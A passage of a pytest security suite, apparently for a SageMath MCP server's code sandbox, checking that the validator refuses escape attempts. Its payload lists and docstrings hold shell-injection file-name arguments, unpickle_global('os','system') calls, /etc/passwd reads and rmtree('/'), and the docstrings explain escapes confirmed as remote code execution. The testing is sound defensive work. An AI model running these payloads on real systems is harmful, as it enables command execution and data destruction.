@pytest.mark.parametrize(
    "label,payload",
    [
        # The reason `eval` may be an identifier: the danger is the attribute.
        ("latex.eval runs the toolchain", "latex.eval" "('\\\\LaTeX')"),
        ("eval on any object", "obj = 1\nobj.eval" "('1+1')"),
        # Unbound, the names are refused by deny-by-default: they are absent
        # from builtins, from the namespace and from the allowlist.
        ("eval unbound", "eval" "('1+1')"),
        ("vars unbound", "vars()"),
        ("locals unbound", "locals()"),
        ("input unbound", "input()"),
        # And the primitives with no mathematical use stay refused outright.
        ("exec", "exec('x=1')"),
        ("open", "open('/etc/passwd')"),
        ("globals", "globals()"),
        ("compile", "compile('1', '<s>', 'eval')"),
        ("getattr", "getattr(matrix, 'save')"),
    ],
)
def test_the_attribute_only_names_are_still_shut_where_they_bite(label, payload) -> None:
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_the_released_identifiers_reach_nothing() -> None:
    """The ground under the attribute-only list, checked three ways.

    `eval`, `vars`, `locals` and `input` are usable as identifiers now. That is
    safe only while the bare name resolves to nothing at all -- so this asserts
    the three places it could resolve from: the restricted builtins, the worker
    namespace, and the generated allowlist. `getattr` is the counter-example
    and stays fully forbidden: it *is* in the builtins, because Sage needs it.
    """
    pytest.importorskip("sage.all")
    from sagemath_mcp import _sage_worker
    from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES

    builtins = _sage_worker._restricted_builtins()
    namespace = _sage_worker._build_namespace()

    for name in SECURITY_POLICY.forbidden_attribute_only_names:
        assert name not in builtins, f"{name} is reachable as a builtin"
        assert name not in namespace, f"{name} is live in the worker namespace"
        assert name not in ALLOWED_CALLER_NAMES, f"{name} is offered by the allowlist"

    assert "getattr" in builtins, (
        "getattr left the builtins -- if that is deliberate it can leave "
        "forbidden_call_names too, and this test should say so"
    )


SHELL_INJECTION_PAYLOADS = [
    ("has-file", "latex.has_file('x; id > /tmp/pwned')"),
    ("check-file", "latex.check_file('y; whoami > /tmp/pwned')"),
    ("add-package", "latex.add_package_to_preamble_if_available('z; touch /tmp/pwned')"),
    # Reached through any object, not only `latex`: the capability is the method.
    ("via-another-object", "SR.has_file('x; id > /tmp/pwned')"),
]


@pytest.mark.parametrize(
    "code", [c for _, c in SHELL_INJECTION_PAYLOADS],
    ids=[i for i, _ in SHELL_INJECTION_PAYLOADS],
)
def test_the_methods_that_shell_out_are_refused(code: str) -> None:
    """`latex(obj)` is a string builder; `latex` is an object with a shell in it.

    Confirmed as remote code execution against SageMath 10.9, writing
    `uid=1001(sage)` to disk:

        latex.has_file('x; id > /tmp/pwned')

    because `Latex.has_file` runs `call("kpsewhich %s" % file_name, shell=True)`
    -- caller string, interpolated, `shell=True`. `check_file` reaches it too,
    and `add_package_to_preamble_if_available` calls `has_file` in turn.

    The name was re-offered on the reasoning that `latex(...)` builds a string
    and never wrote anything, which is true of the *call* and not of the object:
    allowlisting a name hands over every method hanging off it. That is the same
    shape as the factory guard -- the allowlist governs names, and an object's
    methods escape it.

    Refusing every attribute on `latex` was the first fix and was too broad: it
    also refused 56 examples from SageMath's own doctests --
    `latex.extra_preamble(...)`, `latex.matrix_delimiters(...)` -- which build
    strings and set state. The corpus test caught that, which is what it is for.

    So the three methods are named instead. That is name-chasing, and the reason
    it is defensible here rather than in the `attrcall` rounds: the capability is
    the method, not the object, and the method reaches a shell whatever holds it.
    """
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(code))


TOKEN_SCREEN_SHELL_AND_WRITE_ESCAPES = [
    ("has-file", "latex.has_file('x; id > /tmp/pwned') or [1..2]"),
    ("check-file", "latex.check_file('y; whoami > /tmp/pwned') or [1..2]"),
    ("via-another-object", "SR.has_file('x; id > /tmp/pwned') or [1..2]"),
    ("gp-interpreter", "Dokchitser(1).gp() or [1..2]"),
    ("save-image", "plot(sin(x), (x,0,1)).save_image('/tmp/pwn.png') or [1..2]"),
    ("write-to-eps", "graphs.PetersenGraph().write_to_eps('/tmp/pwn') or [1..2]"),
]


@pytest.mark.parametrize(
    "code",
    [c for _, c in TOKEN_SCREEN_SHELL_AND_WRITE_ESCAPES],
    ids=[i for i, _ in TOKEN_SCREEN_SHELL_AND_WRITE_ESCAPES],
)
def test_shell_out_methods_are_refused_on_the_unparseable_path_too(code: str) -> None:
    """The AST path refuses `latex.has_file(...)`; the token fallback must as well.

    `validated_expression` runs full AST validation only when the fragment
    parses as a Python expression. Wrapping the call in Sage-only syntax the
    Python parser rejects -- the ellipsis range `[1..2]` -- makes `ast.parse`
    fail, so the fragment falls to `_screen_unparseable_fragment`, a token-level
    screen. It once built its denylist from the call-name and attribute-parent
    tuples only, omitting `forbidden_attribute_names` and the
    save/dump/export/write prefixes, so `has_file`, `save_image` and friends
    sailed through and reached `sage_eval` under the trusted policy:

        calculate_expression("latex.has_file('z; touch /tmp/pwned') or [1..2]")

    ran `call("kpsewhich z; touch /tmp/pwned", shell=True)` -- remote code
    execution -- and the `save_image`/`write_to_eps` variants wrote a
    caller-chosen file. The screen now applies the attribute denylists to every
    NAME token, closing the fallback the same way the AST path is closed above.
    """
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError, match="security policy"):
        validated_expression(code)


def test_latex_the_function_still_works() -> None:
    """The 1,387 refusals that relaxation was for stay fixed -- and they were
    the *calls*, which is the part that matters and is unchanged.

    Amended 2026-09-21 (item 92). This used to assert that
    `latex.extra_preamble()` and `latex.matrix_delimiters(...)` validate too,
    on the grounds that those two are harmless. They are, today, and for a
    reason that is a property of this server rather than of the object:
    nothing here ever compiles LaTeX, so setting a preamble is inert.

    What made that untenable is the shape, not those two methods. `latex` has
    thirteen public attributes; four run a toolchain, and `latex.has_file`
    ran `call("kpsewhich %s" % name, shell=True)` as the container user on
    10.9. Refusing four by name is the enumeration item 79 had to abandon for
    the `sage` tree -- the list is only ever as good as what someone thought
    of, and a fourteenth attribute in some future Sage would not be on it.

    So attribute access on `latex` is now deny-by-default. Measured against
    the corpus, that costs 49 examples and keeps 1,408 calls.
    """
    for code in (
        "latex(x^2 + 1)",
        "str(latex(matrix([[1, 2], [3, 4]])))",
        "latex(pi)",
    ):
        validate_module(ast.parse(code))


ALIAS_FORMS = [
    ("assign", "f = latex.has_file\nf('x; id > /tmp/pwned')"),
    ("list", "[latex.has_file][0]('x; id > /tmp/pwned')"),
    ("lambda-default", "(lambda f=latex.has_file: f('x; id > /tmp/pwned'))()"),
    ("bare-reference", "latex.has_file"),
    ("tuple", "(latex.has_file,)[0]('x')"),
    ("dict-value", "{'f': latex.has_file}['f']('x')"),
    # Not `latex`: the rule is about the method, so any holder must be refused.
    ("popen-alias", "g = SR.popen\ng()"),
    ("rmtree-alias", "h = SR.rmtree\nh('/')"),
]


@pytest.mark.parametrize(
    "code", [c for _, c in ALIAS_FORMS], ids=[i for i, _ in ALIAS_FORMS],
)
def test_a_forbidden_attribute_cannot_be_reached_by_alias(code: str) -> None:
    """Refusing the call and permitting the reference refuses nothing.

    Confirmed against SageMath 10.9: each of the first three wrote
    `uid=1001(sage)` to disk.

        f = latex.has_file; f('x; id > /tmp/pwned')
        [latex.has_file][0]('x; id > /tmp/pwned')
        (lambda f=latex.has_file: f('x; id > /tmp/pwned'))()

    The rule was written at the call site -- `Call(func=Attribute(...))` -- so
    binding the bound method to a name and calling the name passed validation.
    My own regression: I had written the check on the attribute node, then
    removed it as a duplicate of the call-site one. It was the broader of the
    two, not a duplicate.

    Wider than `latex`, and it predates that: `popen`, `rmtree` and the `spawn*`
    family have been on this list far longer, guarded the same call-only way, so
    an alias reached them too.
    """
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(code))


# --- Imports that change nothing are dropped, not refused -----------------------
# Callers cannot import, and that rule is load-bearing (item 27). But much of
# what arrives would achieve nothing -- a reflex `import numpy as np` nothing
# reads, a name the namespace already holds -- and refusing those costs the
# whole snippet for no gain. The safety argument for every shape dropped below
# is one: nothing is imported, so nothing new becomes reachable.


@pytest.mark.parametrize(
    "label,payload",
    [
        ("unused reflex import", "import numpy as np\nmatrix(QQ, [[1, 2], [3, 4]]).det()"),
        ("unused plain import", "import os\n2 + 2"),
        ("a name already offered",
         "from sage.rings.integer import Integer\nInteger(6).divisors()"),
        ("an offered name, aliased",
         "from sage.functions.log import exp as e_pow\ne_pow(0)"),
        ("several offered names", "from sage.all import matrix, vector\nmatrix(QQ, [[1]])"),
        ("star import of the namespace", "from sage.all import *\n2 + 2"),
        ("stdlib name Sage means the same by",
         "from math import factorial\nfactorial(5)"),
    ],
)
def test_an_import_that_changes_nothing_is_dropped(label, payload) -> None:
    """Each of these validates, because the import is removed before it is judged."""
    module = rewrite_permitted_imports(
        ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    assert not [
        node for node in ast.walk(module)
        if isinstance(node, (ast.Import, ast.ImportFrom))
    ], f"{label}: the import survived the rewrite"
    validate_module(module, code=payload, policy=SECURITY_POLICY)


def _false_friend_entries() -> list[tuple[str, str]]:
    from sagemath_mcp.refusals import _FALSE_FRIENDS

    return sorted(_FALSE_FRIENDS)


@pytest.mark.parametrize("module,name", _false_friend_entries())
def test_an_import_whose_name_means_something_else_in_sage_is_refused(module, name) -> None:
    """`from itertools import product` names only an offered name, so it was
    dropped as changing nothing, and the caller silently got Sage's symbolic
    `product`: `list(product([1, 2], [3, 4]))` was `[3, 4, 3, 4]` (item 137).
    These imports stay in place, so the validator refuses them and says what
    the name means in Sage and what to write instead."""
    from sagemath_mcp.refusals import _FALSE_FRIENDS

    for payload in (f"from {module} import {name}", f"from {module} import {name} as f"):
        module_tree = rewrite_permitted_imports(
            ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
        )
        assert any(
            isinstance(node, ast.ImportFrom) for node in ast.walk(module_tree)
        ), f"{payload}: the import was dropped"
        with pytest.raises(SecurityViolation) as excinfo:
            validate_module(module_tree, code=payload, policy=SECURITY_POLICY)
        message = str(excinfo.value)
        assert "refused, not dropped" in message, message
        assert _FALSE_FRIENDS[(module, name)] in message, message


@pytest.mark.parametrize(
    "module,name",
    [("numpy.random", "shuffle"), ("numpy.random", "beta"), ("scipy.stats", "norm"),
     ("scipy.stats", "t")],
)
def test_every_name_from_a_sampling_module_is_refused(module, name) -> None:
    """`numpy.random` and `scipy.stats` name samplers and distributions that are
    SageMath's special functions here: `from numpy.random import beta` then
    `beta(2, 3)` was 1/12, the Beta function, not a draw. Each name from them is
    refused with the module's advice, not just the ones known to differ."""
    from sagemath_mcp.refusals import _FALSE_FRIEND_MODULES

    payload = f"from {module} import {name}"
    module_tree = rewrite_permitted_imports(
        ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(module_tree, code=payload, policy=SECURITY_POLICY)
    assert _FALSE_FRIEND_MODULES[module] in str(excinfo.value)


def test_a_false_friend_beside_a_name_to_spell_gets_both_answers() -> None:
    """`log2` means the constant log(2) in Sage and `log10` is not bound at all:
    one refusal says both."""
    from sagemath_mcp.refusals import _FALSE_FRIENDS

    payload = "from math import log2, log10, sqrt"
    module_tree = rewrite_permitted_imports(
        ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(module_tree, code=payload, policy=SECURITY_POLICY)
    message = str(excinfo.value)
    assert _FALSE_FRIENDS[("math", "log2")] in message, message
    assert "SageMath spells 'log10' as log(x, 10)" in message, message
    # Once, though two names come from the same sampling module.
    payload = "from numpy.random import beta, gamma"
    module_tree = rewrite_permitted_imports(
        ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    with pytest.raises(SecurityViolation) as excinfo:
        validate_module(module_tree, code=payload, policy=SECURITY_POLICY)
    message = str(excinfo.value)
    assert message.count("numpy.random") == 1, message


@pytest.mark.parametrize("allowlist", ["allowlist", "allowlist_passagemath"])
def test_every_false_friend_is_a_name_sage_offers(allowlist) -> None:
    """An entry only matters while the import would be dropped, which is while
    the name is offered. One that stops being offered is refused anyway, with
    the module's advice, and its entry should go."""
    import importlib

    from sagemath_mcp.refusals import _FALSE_FRIENDS

    offered = importlib.import_module(f"sagemath_mcp.{allowlist}").ALLOWED_CALLER_NAMES
    assert not [entry for entry in _FALSE_FRIENDS if entry[1] not in offered]


@pytest.mark.parametrize(
    "label,payload",
    [
        ("cython compiler",
         "from sage.misc.cython import compile_and_load\ncompile_and_load('x')"),
        ("gp interface", "from sage.interfaces.gp import Gp\nGp()"),
        ("unpickle_global",
         "from sage.misc.persist import unpickle_global\nunpickle_global('os', 'system')"),
        ("os under a fresh name", "from sage.all import os as m\nm.getuid()"),
        ("os under an offered name", "from sage.all import os as Integer\nInteger.getuid()"),
        ("a withheld name aliased", "from sage.misc.sh import sh as helper\nhelper('id')"),
        ("plain import of a used module", "import sage.misc.persist\nsage.misc.persist"),
        ("numpy, used", "import numpy as np\nnp.array([1, 2])"),
        ("star import of a used module",
         "from sage.misc.persist import *\nunpickle_global('os', 'system')"),
        # An unused from-import is NOT dropped: it names a specific object, and a
        # caller asking for one this server does not offer is told now rather
        # than on the next call, when the failure has moved to a bare name.
        ("unused from-import", "from sage.misc.persist import unpickle_global\n2 + 2"),
        ("unused from-import of a Sage internal",
         "from sage.algebras.askey_wilson import AlgebraMorphism\n2 + 2"),
    ],
)
def test_an_import_that_would_change_something_is_still_refused(label, payload) -> None:
    module = rewrite_permitted_imports(
        ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    with pytest.raises(SecurityViolation):
        validate_module(module, code=payload, policy=SECURITY_POLICY)


def test_the_rewrite_binds_the_offered_object_and_not_the_module_path() -> None:
    """What the caller ends up with is what they could already read.

    `from sage.misc.persist import Integer as n` names a module nobody may touch
    and asks for an object everybody may. The rewrite never imports the module,
    so the value bound is the namespace's `Integer` -- and if the name asked for
    were `unpickle_global`, no amount of aliasing would help.
    """
    payload = "from sage.misc.persist import Integer as n\nn(6)"
    module = rewrite_permitted_imports(
        ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    assignments = [node for node in module.body if isinstance(node, ast.Assign)]
    assert len(assignments) == 1
    assert assignments[0].targets[0].id == "n"
    assert assignments[0].value.id == "Integer"
    validate_module(module, code=payload, policy=SECURITY_POLICY)

    smuggle = "from sage.misc.persist import unpickle_global as n\nn('os', 'system')"
    rewritten = rewrite_permitted_imports(
        ast.parse(smuggle), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
    )
    with pytest.raises(SecurityViolation):
        validate_module(rewritten, code=smuggle, policy=SECURITY_POLICY)


def test_a_refused_import_says_what_to_use_instead() -> None:
    """The message is the fix when the import genuinely asks for something new."""
    for payload, expected in (
        ("import numpy as np\nnp.linalg.det([[1, 2]])", "matrix\\(RDF"),
        ("import scipy\nscipy.integrate.quad(lambda t: t, 0, 1)", "numerical_integral"),
        ("import sympy\nsympy.diff(1)", "superset"),
    ):
        module = rewrite_permitted_imports(
            ast.parse(payload), offered=ALLOWED_CALLER_NAMES, policy=SECURITY_POLICY
        )
        with pytest.raises(SecurityViolation, match=expected):
            validate_module(module, code=payload, policy=SECURITY_POLICY)


def test_the_import_rewrite_is_inert_when_the_allowlist_is_off() -> None:
    """The early return in `rewrite_permitted_imports`, which nothing reached.

    The rewrite exists to drop imports that change nothing *given* an allowlist
    to check them against. With `enforce_name_allowlist` off there is no such
    list, so it hands the module back untouched and lets the ordinary rules
    decide -- the configuration a deployment gets from
    `SAGEMATH_MCP_SECURITY_ENABLED=false` and the one `trusted_policy()` uses
    for generated code, which must keep its own imports.

    Untested, this was the last line between the suite and its 100% gate.
    """
    from dataclasses import replace

    from sagemath_mcp.imports import rewrite_permitted_imports

    module = ast.parse("import numpy as np\nnp.array([1, 2])")
    relaxed = replace(SECURITY_POLICY, enforce_name_allowlist=False)

    returned = rewrite_permitted_imports(module, offered=frozenset(), policy=relaxed)

    assert returned is module, "the rewrite must hand back the same module untouched"
    assert any(isinstance(node, ast.Import) for node in ast.walk(returned)), (
        "the import must survive for the ordinary rules to judge"
    )


def test_a_global_declaration_reaches_nothing() -> None:
    """`global` was held back a round longer than `nonlocal`. This is the round.

    Declaring a name global records it as the caller's own, so the question is
    whether that claim can reach an object they could not otherwise have. Two
    rules upstream say no, and each is asserted here: a name that is live but
    not offered is refused whatever authorizes it (item 37), and a name whose
    object the worker scrubbed has nothing left to reach.

    Confirmed against SageMath 10.9 for all three shapes:

        global unpickle_global; unpickle_global = 1   -> reads back 1
        global unpickle_global (no assignment)        -> NameError, the object is gone
        global cython / global attrcall               -> refused by name
    """
    # Still refused by name, declaration or not: these are live, allowlisted, or
    # evaluation primitives.
    for name in ("cython", "attrcall", "sage_input", "preparse", "getattr", "exec"):
        payload = f"def f():\n    global {name}\n    {name} = 1\nf()\n{name}"
        with pytest.raises(SecurityViolation):
            validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)

    # Permitted, and harmless: the object was scrubbed, so the caller can only
    # ever read back their own value.
    for name in ("unpickle_global", "db", "gap", "maxima"):
        payload = f"def f():\n    global {name}\n    {name} = 1\nf()\n{name}"
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)

    # And the declaration buys nothing an assignment does not: both spellings of
    # overwriting an offered name are permitted, which is the point.
    validate_module(ast.parse("SR = 5"), code="SR = 5", policy=SECURITY_POLICY)
    overwrite = "def k():\n    global SR\n    SR = 5"
    validate_module(ast.parse(overwrite), code=overwrite, policy=SECURITY_POLICY)


def test_oversized_code_is_refused_by_length_not_by_the_parser() -> None:
    """The length limit exists; the parser was reaching the input first.

    `max_source_chars` is 131072 and this is 140003, so the policy has an answer
    ready -- "Sage code exceeds maximum length" -- but the worker parsed before
    it validated, and CPython's parser gave up first:

        RecursionError: maximum recursion depth exceeded during ast construction

    Nothing escaped and the worker survived; the cost is a caller told their
    mathematics broke the interpreter when the truth is that it is too long. The
    limit was also decorative for this shape, which is worse than not having one.

    Deep-but-short code was never the problem: `len(len(len(...)))` at 185 levels
    is caught by the AST-depth rule with its own clear message, and that stays.
    """
    from sagemath_mcp.security import check_source_length

    oversized = "x=" + "1+" * 70000 + "1"
    assert len(oversized) > SECURITY_POLICY.max_source_chars

    with pytest.raises(SecurityViolation, match="exceeds maximum length"):
        check_source_length(oversized, SECURITY_POLICY)

    # Ordinary code passes through untouched.
    check_source_length("integrate(x^2, x)", SECURITY_POLICY)


def test_an_injection_suspends_the_allowlist_and_nothing_else() -> None:
    """`A.inject_variables()` creates names no static analysis can know.

    `R.<u, v> = QQ[]` is covered because the preparser binds statically, but
    `R = PolynomialRing(QQ, 'u,v'); R.inject_variables(); u^2 + v` is the same
    mathematics written the other way, and it was refused. A snippet that asks
    for an injection therefore has the *allowlist* half of the deny-by-default
    rule suspended.

    Only that half. The withheld check is the half with the security content --
    every name that is live and not offered stays refused whatever the snippet
    contains -- and suspending the other buys names that are not live at all,
    which are either the injected ones or a NameError. Every other rule is
    untouched, which is what this asserts.
    """
    prefix = "R = PolynomialRing(QQ, 'g')\nR.inject_variables()\n"

    # The point of the change: an unknown name is no longer refused outright.
    validate_module(ast.parse(prefix + "g^2 + 1"), code=prefix, policy=SECURITY_POLICY)

    # And every rule that was doing real work still is.
    for payload in (
        "cython('x')",
        "sage_input(1)",
        "attrcall('save', '/tmp/x')(1)",
        "os.getuid()",
        "().__class__.__bases__[0].__subclasses__()",
        "M = matrix(QQ, [[1]])\nM.save('/tmp/x')",
        "operator.attrgetter('__class__')('')",
    ):
        source = prefix + payload
        with pytest.raises(SecurityViolation):
            validate_module(ast.parse(source), code=source, policy=SECURITY_POLICY)

    # A withheld name -- live, and not offered -- stays refused even here.
    withheld = prefix + "smuggled"
    with pytest.raises(SecurityViolation):
        validate_module(
            ast.parse(withheld), code=withheld, policy=SECURITY_POLICY,
            withheld_names=frozenset({"smuggled"}),
        )

    # Without an injection in the snippet, nothing is suspended.
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse("g^2 + 1"), code="g^2 + 1", policy=SECURITY_POLICY)


# Combinatorial containers with a `.remove` that removes an element from a
# structure -- a tableau cell, a tree child, a bit. Reviewed, and the reason
# `remove` is not a forbidden attribute name: this is what it was refusing.
_COMBINATORIAL_REMOVE = frozenset({
    "Bitset", "IncreasingTableau", "LabelledOrderedTree", "LabelledRootedTree",
    "LittlewoodRichardsonTableau", "OrderedTree", "ParallelogramPolyomino",
    "RibbonShapedTableau", "RibbonTableau", "RootedTree", "RowStandardTableau",
    "QuasiRibbonTableau",  # new in Sage 10.10; ClonableList.remove (list cell removal)
    "SemistandardSuperTableau", "SemistandardTableau", "SkewTableau",
    "StandardSuperTableau", "StandardTableau", "StrongTableau", "Tableau",
    "WeakReversePlanePartition",
})


def test_no_offered_object_answers_to_a_shell_or_filesystem_name() -> None:
    """The guard the `remove`/`system` relaxation actually rests on.

    Those names left `forbidden_attribute_names` on the argument that `os` is
    unreadable and forbidden as a parent, so nothing dangerous could be reached
    through a method of that name. That argument was incomplete, and
    `maxima_calculus` was the counterexample: a live MaximaLib interface, bound
    in the namespace as an alias `sage/calculus/all.py` created, exposing
    `.system`, `.unlink`, `.popen`, `.fork` -- an interface object fabricates
    *every* attribute on demand, so no name-based rule could have covered it.

    The real defence is that no such object is offered, which is a property of
    the namespace rather than of the rules, so it is checked here rather than
    argued. Everything that survives is a combinatorial container whose
    `.remove` takes a cell out of a tableau.

    A new name here means either the object should not be offered, or the method
    name belongs back in `forbidden_attribute_names`.
    """
    pytest.importorskip("sage.all")
    import warnings

    from sagemath_mcp import _sage_worker
    from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES

    capability = ("system", "unlink", "rmdir", "walk", "rmtree", "popen",
                  "spawnv", "fork", "execv")
    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        namespace = _sage_worker._build_namespace()

    offenders: dict[str, list[str]] = {}
    for name in sorted(ALLOWED_CALLER_NAMES):
        value = namespace.get(name)
        if value is None:
            continue
        try:
            found = [method for method in capability if hasattr(value, method)]
        except Exception:  # an object that raises on hasattr is not offering it
            continue
        if found:
            offenders[name] = found

    assert not offenders, (
        "an offered object answers to a shell or filesystem method name, which "
        "is what `remove` and `system` leaving forbidden_attribute_names assumed "
        f"could not happen: {offenders}"
    )

    # `.remove` is checked separately because the answer is not "none": a great
    # deal of combinatorics has one, and that is precisely why the name was
    # freed. The list is reviewed, so an addition has to be looked at.
    removers = set()
    for name in sorted(ALLOWED_CALLER_NAMES):
        value = namespace.get(name)
        try:
            if value is not None and hasattr(value, "remove"):
                removers.add(name)
        except Exception:
            continue
    assert removers <= _COMBINATORIAL_REMOVE, (
        "a new offered object has a .remove that nobody has reviewed: "
        f"{sorted(removers - _COMBINATORIAL_REMOVE)}"
    )


def test_the_length_check_is_silent_when_the_policy_is_off() -> None:
    """`SAGEMATH_MCP_SECURITY_ENABLED=false` disables the policy, this included.

    The limit is part of the policy, not a separate sanity rail, so turning the
    policy off turns it off too. Worth stating rather than assuming: a limit
    that survived the switch would be the only rule that did.
    """
    from dataclasses import replace

    from sagemath_mcp.security import check_source_length

    oversized = "x=" + "1+" * 70000 + "1"
    disabled = replace(SECURITY_POLICY, enabled=False)

    check_source_length(oversized, disabled)   # must not raise

    with pytest.raises(SecurityViolation, match="exceeds maximum length"):
        check_source_length(oversized, SECURITY_POLICY)


@pytest.mark.parametrize(
    "statement,flag,word",
    [
        ("def f():\n    global g\n    g = 1", "forbid_global_stmt", "Global"),
        (
            "def f():\n    def h():\n        nonlocal n\n        n = 1",
            "forbid_nonlocal_stmt",
            "Nonlocal",
        ),
    ],
    ids=["global", "nonlocal"],
)
def test_the_scope_statements_are_still_refusable(statement: str, flag: str, word: str) -> None:
    """Both default to permitted now; the rules behind them still work.

    `global` and `nonlocal` were opened once it was shown they reach nothing a
    module-level assignment does not -- an accumulator inside a function is
    ordinary code, and the names they declare are governed by the withheld rule
    like any other. The refusals stayed in the policy as switches a deployment
    can turn back on, and a switch nothing exercises is a switch nobody knows is
    broken.
    """
    from dataclasses import replace

    strict = replace(SECURITY_POLICY, **{flag: True})

    with pytest.raises(SecurityViolation, match=f"{word} statements are not permitted"):
        validate_module(ast.parse(statement), policy=strict)

    # And with the shipped default, the same code is ordinary mathematics.
    validate_module(ast.parse(statement), policy=SECURITY_POLICY)


FRAGMENT_PAYLOADS = [
    ("unpickle-global", "unpickle_global('os','system')('id > /tmp/pwned')"),
    ("maxima-calculus", "maxima_calculus.system('id > /tmp/pwned')"),
    ("cython", "cython('print(1)')"),
    ("save-session", "save_session('/tmp/pwned')"),
    ("get-remote-file", "get_remote_file('http://x/y')"),
]


@pytest.mark.parametrize(
    "fragment", [f for _, f in FRAGMENT_PAYLOADS], ids=[i for i, _ in FRAGMENT_PAYLOADS],
)
def test_a_tool_parameter_cannot_name_what_the_scrub_removes(fragment: str) -> None:
    """The tool surface's own door, which the namespace scrub does not reach.

    Confirmed as remote code execution against SageMath 10.9 -- it wrote
    `uid=1001(sage)`:

        calculate_expression("unpickle_global('os','system')('id > /tmp/x')")

    Tool parameters are checked by the *fragment* policy, which sets
    `enforce_name_allowlist=False`, because a parameter legitimately names
    things in a template's context. The denylist still applies, which is why
    `attrcall`, `raw_getattr` and `operator` were refused. `unpickle_global` was
    never on the denylist: the namespace scrub handled it -- and the scrub
    cannot reach a fragment, because `sage_eval` evaluates "in namespace of
    sage.all plus locals", not in the worker's namespace.

    So resealing that namespace closes nothing here, whenever it runs. The
    decision has to be made at validation, and the narrow form is the right one:
    refuse exactly the names the scrub removes, since those are the ones relying
    on it. Refusing the whole allowlist instead would cost the tools mathematics
    they legitimately reach for.
    """
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    # The gate wraps the violation for the client, so this is what a caller sees.
    with pytest.raises(ToolError, match="Rejected by the security policy"):
        validated_expression(fragment)


@pytest.mark.parametrize(
    "fragment",
    [
        "x^2 - 1",
        "integrate(sin(x), x)",
        "matrix([[1, 2], [3, 4]]).det()",
        "codes.HammingCode(GF(2), 3).minimum_distance()",
        "graphs.PetersenGraph().chromatic_number()",
        "EllipticCurve([0, 0, 1, -1, 0]).rank()",
    ],
)
def test_the_mathematics_tool_parameters_carry_still_passes(fragment: str) -> None:
    """The other half, and the reason this is narrow rather than an allowlist.

    A parameter names things a template puts in scope -- `codes.HammingCode`,
    `graphs.PetersenGraph` -- which is exactly what the fragment policy exists
    to permit.
    """
    from sagemath_mcp.gates import validated_expression

    validated_expression(fragment)


@pytest.mark.parametrize(
    "fragment",
    [
        # Sage-only syntax the Python parser rejects, so the token screen runs
        # instead of the AST path -- with a scrubbed name riding along. Written
        # without a `;`, which validated_expression now refuses outright before
        # the screen ever runs (see test_a_semicolon_cannot_smuggle_a_statement).
        "R.<xx> = QQ[unpickle_global]",
        "unpickle_global('os','system')('id') if R.<y> = QQ[] else 0",
        "K.<a> = GF(9)[cython]",
    ],
    ids=["generator-prefix", "unparseable-tail", "field-generator"],
)
def test_the_token_screen_refuses_scrubbed_names_too(fragment: str) -> None:
    """The unparseable path had a narrower screen than the parseable one.

    A fragment the Python parser rejects -- Sage's `R.<x> = QQ[]` generator
    syntax, say -- skips AST validation and gets a token screen instead. That
    screen checked `forbidden_call_names` and `forbidden_attribute_parents` but
    not the names the scrub removes, so wrapping `unpickle_global` in generator
    syntax slipped it past the very check added for the parseable case. A name
    is a name whatever surrounds it; both gates must consult the same set.

    (`sage_eval` happens to reject generator syntax, so this specific payload
    would not execute today -- but the screen is the boundary, and it should not
    depend on a downstream accident.)
    """
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    with pytest.raises(ToolError, match=r"is blocked|not a name this server offers"):
        validated_expression(fragment)


def test_the_scrub_covers_sage_eval_and_not_only_the_namespace() -> None:
    """The denylist was decorative on every path through a generated template.

    Caller code runs `exec` against the worker namespace, so scrubbing that
    namespace protects it. A tool's fragment does not: every template is built
    on `sage_eval`, and `sage_eval` resolves against `sage.all`'s own globals
    without ever consulting the namespace it was handed. With the namespace
    scrubbed clean, this returned the real function:

        sage_eval('unpickle_global')   -> cython_function_or_method

    and the same for `cython`, `sh`, `os`, `attrcall`, `get_remote_file` and
    `maxima_calculus` -- every name the denylist removes.

    Nothing was exploitable: a caller string reaching a template must pass
    `validated_expression` first, which enforces the allowlist, and a
    structural test already refuses any template that interpolates without a
    gate. What it meant was that the gate was the *only* lock on that path
    rather than the second, while this file's whole model is that the object
    should not be there either. Found by a review asking why
    `maxima_calculus.system(...)` reached Maxima at all before dying on an ECL
    internal.

    The scrub now removes the names from `sage.all` as well. That is
    process-local and deliberate: a worker whose job is untrusted mathematics
    has no business keeping a shell in its copy of the module.
    """
    pytest.importorskip("sage.all")
    import warnings

    from sagemath_mcp import _sage_worker

    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        _sage_worker._build_namespace()

    from sage.misc.sage_eval import sage_eval

    for name in (
        "unpickle_global", "maxima_calculus", "cython", "sh", "gp", "maxima",
        "os", "sys", "attrcall", "get_remote_file", "load", "fortran",
    ):
        with pytest.raises(NameError):
            sage_eval(name)

    # And what generated code imports by name is still there, or every tool
    # breaks at once -- which is exactly what happened when `sage_eval` itself
    # was stripped, since it comes from a module the denylist removes wholesale.
    import sage.all

    for needed in _sage_worker._TRUSTED_TEMPLATE_IMPORTS:
        assert needed in sage.all.__dict__, (
            f"generated code imports {needed} from sage.all and it is gone"
        )


@pytest.mark.parametrize(
    "fragment",
    [
        "sage.all.unpickle_global('os', 'system')('id')",
